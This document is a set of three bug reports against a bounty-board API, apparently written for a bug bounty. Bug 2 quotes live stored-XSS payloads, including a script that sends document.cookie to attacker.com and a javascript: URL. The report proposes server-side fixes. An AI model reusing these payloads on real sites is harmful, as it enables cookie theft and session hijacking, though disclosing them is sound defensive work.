Bug 1 — Cancelled bounties retain assigned claimer (Severity: Medium)

  Description: Several bounties with status cancelled still have a claimer assigned in the database (e.g., Bounty #262, #286). The status was
  updated but the claimer assignment was never cleaned up, leaving inconsistent data.

  Steps to reproduce:
  1. GET https://www.owockibot.xyz/api/bounty-board
  2. Filter bounties with status cancelled
  3. Observe that Bounty #262 and #286 still have a claimer field populated
  4. Bounty #262 has feedback "submission was empty" but the claimer remains linked

  Expected behavior: When a bounty is cancelled, the claimer field should be set to null so the data remains consistent.

  Impact: Inconsistent data in the DB. Could cause issues if logic is implemented to count active bounties per user or if re-claiming of
  cancelled bounties is allowed.

  ---
  Bug 2 — API still serves unsanitized XSS payloads in JSON responses (Severity: High)

  Description: Although XSS vulnerabilities in comments and submission_url were previously reported (bounties #290/#291), the issue was never
  patched — the API continues to serve these payloads without sanitization. Any frontend consuming /api/bounty-board that renders comments or
  submission_url using innerHTML will execute malicious code.

  Steps to reproduce:
  1. GET https://www.owockibot.xyz/api/bounty-board
  2. Find Bounty #291 → comments field contains: <script>fetch("https://attacker.com/?c="+document.cookie)</script>
  3. Find Bounty #290 → submission_url field contains: javascript:alert(document.cookie)
  4. These payloads are still live in the API response, neither sanitized nor removed

  Expected behavior: Dangerous content should be escaped or stripped server-side before being stored or served. submission_url should validate
  against an allowlist of URL schemes (http/https only).

  Impact: Any third-party integration or new frontend consuming this API without escaping HTML is vulnerable to cookie theft and session
  hijacking.

  ---
  Bug 3 — Inconsistent timestamp formats in API response (Severity: Low)

  Description: The API returns timestamps in two different formats inconsistently across bounty records.

  Steps to reproduce:
  1. GET https://www.owockibot.xyz/api/bounty-board
  2. Some bounties use format: .631725+00:00 (explicit UTC offset)
  3. Others use format: .328Z (Z suffix for UTC)

  Expected behavior: All timestamps should use a single standardized ISO 8601 format.

  Impact: Any client parsing dates with a strict format will fail intermittently. Should be standardized to one format across all records.
